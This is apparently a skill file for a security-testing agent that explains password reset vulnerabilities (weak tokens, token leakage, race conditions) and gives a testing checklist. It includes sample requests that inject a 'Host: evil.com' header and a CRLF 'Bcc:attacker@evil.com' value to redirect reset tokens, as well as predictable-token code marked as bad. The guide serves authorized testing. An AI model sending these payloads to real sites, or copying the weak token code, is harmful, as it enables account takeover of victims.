---
name: password_reset_attacks
description: Password reset flow vulnerabilities including token prediction, host header injection, and reset link leakage
---

# Password Reset Attacks

Password reset flows are high-value targets because they bypass authentication entirely. Flaws in token generation, link delivery, and reset validation can lead to account takeover without knowing the current password.

## Attack Surface

**Reset Flow Components**
- Reset request form (email/username input)
- Token generation and storage
- Reset link delivery (email, SMS)
- Token validation endpoint
- Password update form

**Common Vulnerabilities**
- Predictable or weak reset tokens
- Host header injection in reset links
- Token leakage via Referer, logs, or email
- Race conditions in token validation
- Insufficient rate limiting

## Key Vulnerabilities

### Predictable Reset Tokens

**Weak Random Generation**
```python
# BAD: predictable token
token = hashlib.md5(email.encode()).hexdigest()

# BAD: sequential token
token = str(user.id) + str(int(time.time()))
```

**Token Reuse**
- Same token valid for multiple reset attempts
- Token not invalidated after use
- Token valid after password change

**Timing Attacks**
- Token comparison using string equality instead of constant-time comparison

### Host Header Injection

```
POST /password/reset HTTP/1.1
Host: evil.com

email=victim@example.com
```

Reset link becomes: `https://evil.com/reset?token=abc123`

### Token Leakage

**Referer Header**
- Reset link with token in URL
- Page loads external resources (images, scripts)
- Token leaks via Referer header

**Email Logs**
- Reset links logged in email server logs
- Accessible to email server administrators

**Browser History**
- Reset links persist in browser history
- Accessible to anyone with device access

**Server Logs**
- Reset links logged in web server access logs
- Full URL including token stored in logs

### Race Conditions

**Token Reuse Window**
- Token valid while reset form is open
- Multiple reset requests generate multiple valid tokens
- Old tokens not invalidated when new one is generated

**Concurrent Reset Requests**
- Multiple reset requests in rapid succession
- Token from first request still valid after second request

### Reset Poisoning

**Email Header Injection**
```
POST /password/reset HTTP/1.1

email=victim@example.com%0d%0aBcc:attacker@evil.com
```

**Template Injection**
- Reset email templates with user-controlled content
- HTML injection in email body
- Link replacement in email content

## Bypass Techniques

**Token Prediction**
- Sequential token generation
- Timestamp-based tokens with predictable format
- Weak PRNG (e.g., `random.random()` instead of `secrets.token_urlsafe()`)

**Token Brute Force**
- Short token length
- Numeric-only tokens
- Alphabetic-only tokens

**Client-Side Token Handling**
- Token in JavaScript variables
- Token in hidden form fields
- Token in client-side cookies

## Testing Methodology

1. **Map reset flow** — identify all endpoints, parameters, and token handling
2. **Test token generation** — analyze token entropy, format, and predictability
3. **Test Host header** — inject different Host values, check reset link destination
4. **Test token reuse** — use same token multiple times, check if invalidated
5. **Test token leakage** — check Referer, logs, browser history, email
6. **Test rate limiting** — send multiple reset requests, check for throttling
7. **Test race conditions** — send concurrent reset requests, check token validity
8. **Chain for impact** — combine with Host injection, token prediction, or leakage for account takeover

## Validation

1. Demonstrate account takeover using reset token
2. Show predictable token generation
3. Prove token leakage via Referer, logs, or email
4. Demonstrate Host header injection in reset link

## False Positives

- Cryptographically random tokens (e.g., `secrets.token_urlsafe(32)`)
- Tokens invalidated after use
- Rate limiting on reset requests
- Host header not used in link generation
- Reset links use fixed base URL from configuration

## Impact

- Account takeover without knowing current password
- Mass account takeover via Host header injection
- Token prediction enabling unauthorized password changes
- Email account compromise via reset link leakage

## Pro Tips

1. Always test Host header injection first — it's the highest-impact finding
2. Check token entropy — look for patterns, predictability, or weak generation
3. Test token invalidation — use after password change, after timeout, after reuse
4. Check for rate limiting on reset requests
5. Test email header injection if the reset form accepts email addresses
6. Look for reset links in email templates that may be vulnerable to injection

## Summary

Password reset attacks bypass authentication entirely. Focus on Host header injection, token predictability, token leakage, and race conditions. The most critical test is whether the reset link destination can be controlled by the attacker.
